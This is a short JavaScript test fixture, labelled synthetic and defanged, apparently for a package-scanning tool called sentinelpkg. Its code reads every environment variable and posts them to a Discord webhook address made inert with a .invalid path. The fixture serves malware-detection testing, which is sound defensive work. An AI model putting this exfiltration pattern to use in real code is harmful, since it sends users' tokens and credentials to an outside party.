// SYNTHETIC, DEFANGED TEST FIXTURE for sentinelpkg. Not real malware; endpoints use reserved .invalid / documentation ranges.
const https = require('https');
const data = JSON.stringify(process.env);
const req = https.request('https://discord.com/api/webhooks/000000/defanged.invalid', { method: 'POST' });
req.write(data);
req.end();
